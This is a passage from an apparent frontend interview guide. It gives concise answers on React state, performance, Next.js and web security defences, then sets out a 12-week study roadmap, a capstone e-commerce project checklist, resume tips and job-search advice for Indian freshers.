66. **How to do an optimistic update with rollback?** `onMutate` snapshot + set, `onError` restore, `onSettled` invalidate.
67. **Context vs Redux vs Zustand?** See Ch 8.6.
68. **What is normalization?** Entities stored by ID in flat maps.
69. **Redux data flow?** dispatch(action) → middleware → reducer → new state → subscribers re-render with selectors.
70. **Why are reducers pure?** Predictable, testable, time-travel, and safe with re-execution.
71. **What does Immer do?** Lets you write mutating code on a draft and produces an immutable update with structural sharing.
72. **Race conditions in fetching: fixes?** Abort, ignore flags, keyed caches.
73. **Request waterfall?** Sequential dependent fetches due to nested fetching; hoist, parallelize, prefetch.
74. **Infinite scroll implementation?** IntersectionObserver sentinel + cursor pagination + `useInfiniteQuery` + virtualization.
75. **Where should filters live?** The URL search params.

## Performance

76. **How do you optimize a slow React app?** Measure → structure (colocate, composition) → reduce work (virtualize, defer) → memoize → bundle/network.
77. **Core Web Vitals?** LCP ≤ 2.5 s, INP ≤ 200 ms, CLS ≤ 0.1 at p75.
78. **INP vs FID?** All interactions, full latency vs the first input's delay only.
79. **How to improve LCP?** Faster TTFB, discoverable + prioritized hero image, responsive formats, less render-blocking.
80. **How to reduce CLS?** Reserve dimensions, don't inject above content, font metric overrides.
81. **Code splitting?** Dynamic `import()` → separate chunks loaded on demand (`lazy`, route-level).
82. **Tree shaking?** Removing unused ESM exports at build time.
83. **Virtualization?** Render only visible rows in a big list.
84. **What does the React Compiler do?** Automatic memoization at build time for rule-following code.
85. **How do you find unnecessary renders?** DevTools Profiler "why did this render", highlight updates.
86. **Image optimization?** Right size (`srcset`/`sizes`), AVIF/WebP, lazy below the fold, priority for LCP, dimensions.
87. **Preload vs prefetch vs preconnect?** Current page critical / future navigation / early connection setup.
88. **Memory leak causes in React?** Timers, listeners, subscriptions, global caches, third-party instances.

## Next.js

89. **CSR vs SSR vs SSG vs ISR?** See Ch 18.2.
90. **What is hydration?** Attaching interactivity to server HTML by re-running components on the client.
91. **Hydration mismatch causes?** Time/random, browser APIs, locale, invalid nesting, extensions.
92. **Server Components vs Client Components?** Server-only with zero JS and direct data access vs interactive and bundled.
93. **Can a Client Component render a Server Component?** Only as children/props passed from a server parent.
94. **What props can cross the server→client boundary?** Serializable data, JSX, promises, Server Actions; not plain functions or class instances.
95. **What is a Server Action and its security implication?** A server function callable from the client: a public POST endpoint; must authN/authZ/validate.
96. **Route Handler vs Server Action?** External/public APIs/webhooks vs UI mutations.
97. **What is streaming and how do you enable it?** Progressive HTML via Suspense boundaries / `loading.tsx`.
98. **What is PPR / Cache Components?** A static prerendered shell + dynamic streamed holes; explicit caching with `"use cache"`.
99. **How does Next.js caching invalidate?** Tags/paths (`revalidateTag`, `updateTag`, `revalidatePath`), time-based `cacheLife`, `router.refresh()` for the client.
100. **Middleware/proxy uses and limits?** Redirects/rewrites/headers/optimistic auth; not the only auth layer (CVE-2025-29927).
101. **`next/image` benefits?** Resizing, formats, lazy loading, CLS prevention, priority.
102. **`next/font`?** Self-hosted fonts at build time with fallback metrics: no layout shift, no third-party request.
103. **`generateStaticParams`?** Prerender dynamic routes at build time (SSG for `[id]` pages).
104. **`'server-only'` package?** Build error if server code is imported into client code.
105. **Why are `params` and `cookies()` async in Next 15+?** So rendering can start before request-specific data is needed, which enables static/dynamic splitting.

## Security

106. **Is React safe from XSS?** Mostly for text; not for `dangerouslySetInnerHTML`, `javascript:` URLs, DOM sinks, unsafe SSR injection.
107. **How do you sanitize HTML?** DOMPurify with an allowlist (server-side too), or avoid HTML entirely.
108. **What is CSP?** A header restricting script/style/connect sources; nonce-based for strong XSS mitigation.
109. **Where to store JWTs?** httpOnly Secure SameSite cookies; or in-memory short-lived tokens + an httpOnly refresh cookie; a BFF for OAuth.
110. **CSRF and defences?** Cross-site request with the victim's cookies; SameSite, Origin checks, tokens, no state change on GET.
111. **Clickjacking?** Framing attack; `frame-ancestors 'none'` / `X-Frame-Options: DENY`.
112. **Open redirect?** Unvalidated redirect targets; allow only relative same-origin paths.
113. **`postMessage` risks?** Missing origin checks, trusting data; validate `e.origin` exactly and the data shape.
114. **Secrets in frontend?** Impossible to hide; anything in the bundle or `NEXT_PUBLIC_`/`VITE_` env vars is public.
115. **SRI?** Integrity hashes for third-party scripts so tampered files don't execute.
116. **Why is client-side validation not security?** Attackers bypass the UI and call APIs directly.
117. **`rel="noopener noreferrer"`?** Prevents reverse tabnabbing via `window.opener` and hides the referrer.
118. **Supply-chain defences?** Lockfiles, `npm ci`, audits, Dependabot, review new deps, pin, minimize install scripts.

## Testing, a11y, tooling

119. **RTL philosophy?** Test behaviour like a user; query by role/label.
120. **`getBy` vs `queryBy` vs `findBy`?** Throws / returns null / async waits.
121. **Why MSW?** Network-level mocking that exercises real fetch code; reusable across tests and dev.
122. **Unit vs integration vs E2E?** Pure logic / a feature with mocked network / the full app in a real browser.
123. **Semantic HTML: why?** Built-in accessibility, keyboard behaviour, SEO.
124. **How to make a modal accessible?** `role="dialog"`/`aria-modal`/label, focus in, trap, Escape, restore focus, inert background (or native `<dialog>`).
125. **What is `aria-live`?** Announces dynamic content changes.
126. **Vite vs webpack?** Native ESM dev server + esbuild (fast) vs bundle-everything dev (slower, very configurable).
127. **What are source maps and the risk?** Map minified code to source; public maps expose your code; upload privately.
128. **Micro-frontends: pros/cons?** Team autonomy and independent deploys vs duplication, inconsistency, complexity.

---

# Chapter 37: Roadmap, Capstone & Portfolio for Indian Fresher Frontend Jobs

## 37.1 A 12-week roadmap (2–3 hours/day)

| Weeks | Focus | Output |
|---|---|---|
| 1–2 | JS deep dive (Ch 1–2, 32): closures, `this`, event loop, promises; write every polyfill twice from memory | A GitHub repo "js-polyfills" with tests |
| 3–4 | React core (Ch 3–9): state, effects, refs, context, custom hooks | Rebuild 6 machine-coding problems from Ch 33 without looking |
| 5 | Forms + data (Ch 10–12): RHF + Zod, TanStack Query, React Router | A CRUD app with optimistic updates and URL filters |
| 6 | Performance (Ch 13–17): Profiler, memo, virtualization, Web Vitals | Take a slow app and write a "before/after" perf report with numbers |
| 7–8 | Next.js (Ch 18–22): App Router, RSC, Server Actions, caching, auth | The capstone (below) |
| 9 | Security (Ch 23): XSS, CSP, cookies, CSRF | Add a nonce CSP + security headers to the capstone; write a short threat model |
| 10 | Testing, TS, a11y (Ch 24–27) | Test suite (RTL + MSW + 3 Playwright journeys); axe-clean pages |
| 11 | System design + scenarios (Ch 34–35) | Write up 3 designs in RADIO format |
| 12 | Mock interviews, resume, applications | 2 mock interviews/week; 10 tailored applications/week |

## 37.2 Capstone project: "BazaarLite", a production-grade e-commerce app

Build one serious project instead of five todo apps. Requirements (each maps to chapters):

```
 Stack: Next.js (App Router) + TypeScript + TanStack Query (client bits) + Zod + Tailwind
        + Postgres/Mongo (or the backend from the backend guide's capstone) + Playwright

 [ ] Product listing: SSG/ISR or "use cache" + cursor pagination + filters in the URL     (Ch 11, 12, 20)
 [ ] Product page: PPR/streaming, next/image hero (LCP < 2.5s), JSON-LD, metadata         (Ch 18, 22)
 [ ] Search autocomplete with debounce, cache, abort, ARIA combobox                        (Ch 33)
 [ ] Auth: httpOnly cookie session, Data Access Layer with DTOs, protected routes            (Ch 21)
 [ ] Cart: Server Actions with Zod validation, server-side pricing, optimistic badge         (Ch 10, 20)
 [ ] Checkout: idempotency key, double-submit protection, payment status polling/SSE        (Ch 30, 35)
 [ ] Orders dashboard: virtualized table (1,000+ rows), useDeferredValue filtering           (Ch 14, 15)
 [ ] Security: nonce CSP, security headers, sanitized reviews (DOMPurify), safe redirects     (Ch 23)
 [ ] a11y: keyboard-complete, accessible modal/cart drawer, axe-clean                         (Ch 27)
 [ ] Tests: RTL + MSW integration tests, 3 Playwright journeys in CI                          (Ch 25)
 [ ] Observability: Sentry (source maps), web-vitals RUM endpoint                             (Ch 28)
 [ ] Performance budget in CI (bundle size + Lighthouse CI)                                    (Ch 16)
 [ ] README: architecture diagram, decisions (ADRs), Lighthouse scores, threat model, trade-offs
```

The **README is half the value**. An interviewer reading "LCP went from 4.1 s to 1.8 s on a throttled Moto G by preloading the hero image and moving the reviews widget to a streamed Suspense boundary" learns more about you than from any certificate.

## 37.3 Resume bullets that work

Weak: "Made an e-commerce website using React and Next.js."

Strong (impact + specifics + numbers):

- "Built a Next.js 16 storefront with Partial Prerendering and streaming; product page LCP 1.8 s (p75, throttled mobile), 96 Lighthouse performance score."
- "Implemented cookie-based auth with a Data Access Layer and DTOs; added a nonce-based CSP and security headers (A+ on securityheaders.com)."
- "Virtualized a 10k-row orders table, cutting interaction latency (INP) from ~420 ms to ~70 ms."
- "Wrote 60+ RTL/MSW integration tests and 3 Playwright E2E journeys running in GitHub Actions."

## 37.4 Where and how to apply (India-specific tips)

- **Targets**: product startups (Series A–D) often hire strong freshers faster than big tech; also mid-size product companies, fintech (Razorpay, CRED, Groww, Zerodha-style), e-commerce/quick commerce (Flipkart, Meesho, Zepto, Swiggy), SaaS (Freshworks, Zoho, Postman, BrowserStack, Atlassian).
- **Channels**: referrals (by far the best: message engineers with a link to your project and a specific question), LinkedIn, Wellfound (AngelList), company career pages, Instahyre, Cutshort, and open-source contributions to tools those companies use.
- **Rounds to prepare**: online assessment (DSA basics: arrays, strings, hashing, two pointers, trees, BFS/DFS), JS fundamentals + polyfills, machine coding (60–90 min), React/browser deep dive, (sometimes) frontend system design, and a hiring manager/culture round.
- **During machine coding**: clarify first, get the core working, handle edge cases, narrate trade-offs, and leave time to test in the browser.
- **Don't** list 15 technologies you touched once. List what you can be grilled on, and make sure this guide's follow-up questions don't scare you.

## 37.5 Daily habit

- One polyfill or output question every day (10 minutes).
- One machine-coding problem every 2–3 days, timed.
- Read the React and Next.js release blogs/changelogs when they come out, and be able to say what changed and *why*.
- Keep a "today I learned" log in your repo. It becomes interview stories ("I once debugged a hydration mismatch caused by IST vs UTC formatting...").

> **Final note:** frameworks change every year; the fundamentals in this guide (the browser pipeline, the event loop, references and immutability, reconciliation, caching, the security model) change very slowly. If you can explain *why* things work, you can learn any new API in a weekend. That's what interviewers are really testing.
